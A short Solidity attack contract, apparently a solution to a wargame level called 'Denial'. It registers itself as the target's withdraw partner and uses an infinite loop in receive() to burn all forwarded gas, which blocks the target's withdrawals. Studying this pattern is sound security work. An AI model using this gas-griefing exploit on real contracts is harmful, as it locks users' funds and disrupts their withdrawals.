// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "./Denial.sol";

contract AttackDenial {
    Denial immutable denial;

    constructor(address _denial) {
        denial = Denial(payable(_denial));
        denial.setWithdrawPartner(address(this));
    }

    receive() external payable {
        while (true) {
            uint256 whatever = 1;
        }
    }
}
